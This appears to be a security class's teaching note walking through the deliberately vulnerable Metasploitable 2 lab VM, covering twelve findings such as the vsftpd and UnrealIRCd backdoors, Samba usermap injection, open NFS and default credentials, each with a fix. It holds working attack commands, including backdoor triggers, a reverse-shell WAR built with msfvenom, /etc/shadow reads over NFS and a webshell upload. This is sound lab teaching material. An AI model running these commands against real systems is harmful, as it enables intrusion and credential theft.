# Class 28

## Problems
1. ip address can't always be found

# Class 27 — Metasploitable 2 Vulnerability Walkthrough

**Target:** `192.168.64.8` — confirmed **Metasploitable 2** (Ubuntu 8.04, kernel 2.6.x)
**Attacker:** `192.168.64.7`
**Scope:** isolated lab network only. Every script here is non-destructive read-only unless stated.

> Confirmation evidence: HTTP `<title>Metasploitable2 - Linux</title>`, service banners
> `root@metasploitable:/#`, `metasploitable.localdomain`, `irc.Metasploitable.LAN`,
> and the textbook port set. Raw scans are in `msf2_full.txt` / `msf2_ver.txt`.

---

## How to use this note

```bash
cd ~/class/27/exploits
export TARGET=192.168.64.8 LHOST=192.168.64.7
./11_ingreslock_rootshell.sh      # single demo
./13_run_all.sh                  # everything at once
```

Each finding below follows the same shape: **what it is → how the demo works → why it works → how to fix it.**
That last part is the point of the class. Metasploitable is a museum of 2005–2010 design:
almost every bug here is a *configuration and trust* mistake, not exotic memory corruption.

---

## Scoreboard

| # | Port | Service | Vulnerability | CVE | Impact | Verified |
|---|------|---------|---------------|-----|--------|----------|
| 1 | 1524 | ingreslock | Unauthenticated root shell | — | **root** | yes |
| 2 | 21 | vsftpd 2.3.4 | Trojanned binary, `:)` backdoor | CVE-2011-2523 | **root** | yes |
| 3 | 3632 | distccd | Unauthenticated RCE | CVE-2004-2687 | daemon | yes |
| 4 | 445 | Samba 3.0.20 | `usermap_script` username injection | CVE-2007-2447 | **root** | version-confirmed |
| 5 | 6667 | UnrealIRCd 3.2.8.1 | Trojanned download, `AB;` backdoor | CVE-2010-2075 | user | version-confirmed |
| 6 | 5900 | VNC | No authentication at all | — | **root desktop** | yes |
| 7 | 3306 | MySQL 5.0 | `root@%` empty password | — | DB, file read | yes |
| 8 | 2049 | NFS | Exports `/` to `*` | — | full FS read/write | yes |
| 9 | 512-514 | r-services | Trusts source host, no auth | — | user (root w/ rlogin) | yes |
| 10 | 22/23/80 | ssh/telnet/mysql | Default `msfadmin:msfadmin` | — | user → root via sudo | yes |
| 11 | 8180 | Tomcat 5.5 | Manager with `tomcat:tomcat` | — | deploys WAR = RCE | yes |
| 12 | 80 | Apache + web apps | DVWA, phpMyAdmin, Mutillidae, WebDAV, TWiki | mixed | varies | yes |

---

# 1. Unauthenticated root shell on port 1524

**The bug.** The `ingreslock` service (port 1524) on this image was started as a raw
`nc -e /bin/sh` listener **running as root**, with no authentication of any kind.
Anyone who can reach TCP/1524 gets a root prompt.

**Demo** — `exploits/11_ingreslock_rootshell.sh`

```bash
(echo id; sleep 1) | nc -w5 192.168.64.8 1524
```

Observed:

```
root@metasploitable:/# uid=0(root) gid=0(root) groups=0(root)
```

**Why it works.** No credential check and no privilege separation — the listener *is* root.
The TCP connection itself is the entire authentication.

**How to fix.** Bind the helper to `127.0.0.1` and front it with an authenticated wrapper
(e.g. `socat` + TLS + password, or a hardened `mosh`/`sshd`), or drop to a non-root user:

```bash
# only reachable from localhost
nc -l -p 1524 -e /bin/sh -s 127.0.0.1
# or a real login:  mosh-server / ssh -p 1524 user@host
```

---

# 2. vsftpd 2.3.4 backdoor (CVE-2011-2523)

**The bug.** The **official** 2.3.4 tarball was briefly replaced with a trojaned build
on the vendor's download server. Any username containing the smiley `:)` makes the
server fork a root shell on **port 6200**.

**Demo** — `exploits/01_vsftpd_backdoor.sh`

```bash
printf 'USER user:)\r\nPASS x\r\n' | nc -w2 192.168.64.8 21
nc -w5 192.168.64.8 6200      # then type `id`
```

Observed: `uid=0(root) gid=0(root)`

**Why it works.** The trojan lives in the `exec_priv()` path — when it sees `:)` in the
username it runs `bindshell` on 6200 as root. The connection to 21 only *arms* the
backdoor; the shell is a separate listener. Note it is single-shot: once you close it,
you must re-trigger.

**How to fix.** Upgrade past 2.3.4 (2.3.5+), or if pinned, verify the binary hash and
block port 6200 externally. Detection: banner says `220 (vsFTPd 2.3.4)` — that version
alone is enough to flag it.

---

# 3. distccd remote command execution (CVE-2004-2687)

**The bug.** `distccd` trusts the client to say *what command to compile*. It accepts a
fully client-supplied argv, so a crafted request runs arbitrary binaries.

**Demo** — `exploits/03_distccd_rce.py`

```bash
python3 03_distccd_rce.py 192.168.64.8 "id"
# or Metasploit:
#   use exploit/unix/misc/distcc_exec -> gives a shell as 'daemon'
```

Observed via Metasploit: `uid=1(daemon) gid=1(daemon)`

**Why it works.** The distcc protocol has no auth and no sandbox. Anything `PATH`-visible
becomes an execution primitive; `daemon` is enough to pivot and read the filesystem.

**How to fix.** Never expose 3632 beyond the build subnet. Restrict by `--allow`
in `/etc/default/distcc`:

```bash
STARTDISTCC="true"
ALLOWEDNETS="192.168.64.0/24"
LISTENER="192.168.64.8"
```

Or run it inside a container so the blast radius is the container, not the host.

---

# 4. Samba `usermap_script` username injection (CVE-2007-2447)

**The bug.** In `username map script`, Samba passes the attacker-supplied username to
`/bin/sh` without quoting. A username like
`/=`nohup ...` (shell metacharacters) executes commands **as root**, because `smbd` is root.

**Demo** — `exploits/04_samba_usermap.sh`

```bash
smbclient -L //192.168.64.8 -N          # anonymous listing works: proof of exposure
# Metasploit does the injection for you:
#   use exploit/multi/samba/usermap_script  -> root shell
```

Confirmed version: `Samba 3.0.20-Debian` on an anonymous-accessible `WORKGROUP`.

**Why it works.** Two mistakes stack: anonymous binding is allowed, and the username
map path treats a username as shell code. Because `smbd` runs as root, the shell is root.

**How to fix.** Upgrade to Samba ≥ 3.0.25 (or a patched package). Defensively: disable
anonymous access (`map to guest = never`, `restrict anonymous = 2`), and if you use
`username map script`, quote the argument (`` ``arg`` ``) and prefer `map to guest`.

---

# 5. UnrealIRCd 3.2.8.1 backdoor (CVE-2010-2075)

**The bug.** Same story as vsftpd: the official 3.2.8.1 tarball was trojaned. Any IRC
line beginning `AB;` is executed on the server — no registration, no auth.

**Demo** — `exploits/02_unrealircd_backdoor.py`

```bash
python3 02_unrealircd_backdoor.py 192.168.64.8 "id"
```

Version proof (`VERSION` / `004` numeric): `running version Unreal3.2.8.1`.

> **Teaching note:** on this particular box the manual `AB;` probe sometimes returns only
> `451 AB; :You have not registered` instead of command output — the stock IRC parser and
> the trojan both want the line. Run the Metasploit module
> (`exploit/unix/irc/unreal_ircd_3281_backdoor`) for a clean shell; it sends the exact
> `AB;<payload>\n` byte sequence. Verified the version; shell via the module.

**Why it works.** The trojan was injected into the daemon's input handler, so it runs
before registration — no `NICK`/`USER` needed.

**How to fix.** Upgrade to a clean 3.2.9+ build, and verify release hashes before
deploying. Block 6667/6697 from untrusted networks.

---

# 6. VNC with no authentication

**The bug.** `vncserver` was configured without a password. Port 5900 hands out an
interactive X desktop — logged in as **root** — to anyone.

**Demo** — `exploits/05_vnc_nopass.sh`

```bash
vncviewer 192.168.64.8:5900     # press Enter at the password prompt
```

Handshake bytes `RFB 003.003` confirm the service.

**Why it works.** VNC's only auth is the session password; with it unset, the RFB
connection completes straight to the framebuffer.

**How to fix.** Set a password (`vncpasswd`), and tunnel VNC over SSH
(`ssh -L 5900:localhost:5900 user@host`) so nothing listens publicly. Prefer a VNC
build with TLS or wrap it in a VPN.

---

# 7. MySQL `root@%` with an empty password

**The bug.** The DB root account is bound to `%` (all hosts) and has **no password**.

**Demo** — `exploits/06_mysql_empty_root.sh`

```bash
mysql -h 192.168.64.8 -u root -e "select version(); select user,host,password from mysql.user;"
```

Observed: version `5.0.51a-3ubuntu5`, users `root@%`, `guest@%`, `debian-sys-maint@%`, all blank.

**Why it works.** `GRANT` with an empty `IDENTIFIED BY`. Locally that is fine; bound to
`%` it means the entire internet-facing surface has DB root.

**How to fix.**

```sql
SET PASSWORD FOR 'root'@'%' = PASSWORD('Stronger!Pass');
DELETE FROM mysql.user WHERE USER='guest' AND HOST='%'; FLUSH PRIVILEGES;
```

Bind MySQL to `127.0.0.1` unless remote access is genuinely needed. Also: MySQL 5.0 is
EOL (no patches at all), so this is a migration, not just a config change. With DB root
you can `LOAD_FILE('/etc/shadow')` and `SELECT ... INTO OUTFILE` a webshell.

---

# 8. NFS exporting `/` to the world

**The bug.** `/etc/exports` contains `/  *(rw,sync,no_root_squash)` — the whole root
filesystem, to every host, with root privileges preserved.

**Demo** — `exploits/07_nfs_wildcard_mount.sh`

```bash
showmount -e 192.168.64.8                # ->  /  *
sudo mount -t nfs -o vers=3,nolock 192.168.64.8:/ /mnt/msf2
sudo cat /mnt/msf2/etc/shadow
```

**Why it works.** `*` matches every source address. `no_root_squash` means the client's
uid 0 maps to server uid 0, so you edit files as real root.

**How to fix.** Restrict the client list and default to `root_squash`:

```
/srv/share  192.168.64.0/24(rw,sync,root_squash,no_subtree_check)
```

Export `/` only when you truly need the whole tree; it leaks `/etc/shadow` in one step.
Add `all_squash` for public shares. Firewall 111 + 2049.

---

# 9. r-services trust model (512/513/514)

**The bug.** `rexec`, `rlogin` and `rsh` predate SSH. They authenticate by assuming
"you came from a trusted host, from a privileged source port (<1024), with a matching
`~/.rhosts`" — and the Metasploitable config is permissive to the point of no check.

**Demo** — `exploits/08_rservices_trust.sh` (needs root, for the low source port)

```bash
sudo bash -c "echo 'id; uname -a' | nc -p 1023 -w5 192.168.64.8 514"
```

**Why it works.** The privileged source port is the "proof" of identity: only root can
bind it, so the server assumes a trustworthy caller. With `+` in `/root/.rhosts` there
is no host list to satisfy.

**How to fix.** Retire them behind SSH. If kept: list explicit hosts in `.rhosts`
(never `+`), restrict via `hosts.allow`, and firewall 512-514.

---

# 10. Default credentials `msfadmin:msfadmin`

**The bug.** The image ships well-known accounts. `msfadmin` is in the `sudo` group, so
one default pair means user → root.

**Demo** — `exploits/09_default_credentials.sh`

```bash
hydra -l msfadmin -p msfadmin -t 4 192.168.64.8 ssh
telnet 192.168.64.8          # msfadmin / msfadmin
sudo su -                    # same password -> root
```

The same pair opens MySQL, PostgreSQL, FTP, telnet and VNC.

**Why it works.** Nothing forces a change on first boot, and the account has sudo.

**How to fix.** Rotate every default before exposure; enforce a first-login password
change; disable unused accounts and telnet (plaintext) once SSH works; key-only SSH
(`PasswordAuthentication no`).

---

# 11. Tomcat 5.5 manager with `tomcat:tomcat`

**The bug.** The Tomcat manager app on 8180 is reachable with default creds, and the
manager can deploy an arbitrary `.war`.

**Demo** — `exploits/10_tomcat_manager.sh`

```
http://192.168.64.8:8180/manager/html      (tomcat / tomcat)
```

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=192.168.64.7 LPORT=4444 -f war -o shell.war
nc -lvnp 4444
# upload shell.war, then GET http://192.168.64.8:8180/shell/
```

**Why it works.** Deploying an app *is* code execution on a JVM. Default creds are the
only gate, and the old manager has no CSRF protection.

**How to fix.** Change the manager password (`tomcat-users.xml`), delete
`/manager` and `/host-manager` if unused, restrict 8180 to the admin network, and
upgrade off Tomcat 5.5 (EOL).

---

# 12. Deliberately vulnerable web apps on 80

**The bug.** `/dvwa`, `/mutillidae`, `/phpMyAdmin` (root, no password), writable
**WebDAV** at `/dav/`, and `/twiki`. Apache 2.2.8 + PHP 5.2.4.

**Demo** — `exploits/12_web_app_surface.sh`

```bash
for p in / /dvwa/ /mutillidae/ /phpMyAdmin/ /dav/; do
  curl -s -o /dev/null -w "%{http_code} $p\n" "http://192.168.64.8$p"; done
```

WebDAV upload is the fastest kill: `cadaver` or `curl -T` a `.php`/`.cgi` into `/dav/`,
then request it and you have a shell as `www-data`.

**Why it works.** PHP + writable DAV directory + no upload validation. phpMyAdmin with
root/no-password gives SQL → `INTO OUTFILE` webshell.

**How to fix.** Disable DAV where unused; restrict phpMyAdmin to localhost and give root
a password; keep PHP/Apache patched; add `open_basedir`; run workers as a locked-down
user; put `.htaccess` in upload dirs.

---

# Cross-cutting lessons for the class

1. **Default credentials are a root cause, not a nitpick.** `msfadmin`, `tomcat`, empty
   MySQL root, passwordless VNC. All the "detailed" findings here reduce to this.
2. **Two trojaned tarballs (vsftpd, UnrealIRCd) prove you must verify release hashes.**
   Upstream binaries were compromised on the *vendor's own server*.
3. **`%` and `*` are the most expensive characters in config files.** MySQL `root@%`
   and NFS `/ *` each turned a local setting into a global one.
4. **Privilege separation is missing everywhere.** vsftpd backdoor, distccd, Samba,
   port 1524 — all give root/daemon instantly because services run as root.
5. **Old software is the substrate.** MySQL 5.0, PHP 5.2, Apache 2.2, kernel 2.6 —
   all EOL. Config hardening alone cannot fix an unpatched stack.
6. **EOL is not the same as exploitable, and exploitable is not the same as impactful.**
   Teach prioritisation: internet-facing root first, then user-level, then the museum pieces.

---

# Files

```
~/class/27/
├── teaching-note.md        <- this file
├── msf2_full.txt           <- full TCP port scan
├── msf2_ver.txt            <- version detection
└── exploits/
    ├── 00_env.sh           <- TARGET/LHOST/LPORT variables
    ├── 01_vsftpd_backdoor.sh
    ├── 02_unrealircd_backdoor.py
    ├── 03_distccd_rce.py
    ├── 04_samba_usermap.sh
    ├── 05_vnc_nopass.sh
    ├── 06_mysql_empty_root.sh
    ├── 07_nfs_wildcard_mount.sh
    ├── 08_rservices_trust.sh
    ├── 09_default_credentials.sh
    ├── 10_tomcat_manager.sh
    ├── 11_ingreslock_rootshell.sh
    ├── 12_web_app_surface.sh
    └── 13_run_all.sh
```

**Full kill chain for a demo,** in order: `12` (recon) → `11` (instant root, shows the
point) → `01`/`03` (service bugs) → `06`/`07` (data access) → `09` (credential hygiene)
→ then walk the mitigations.
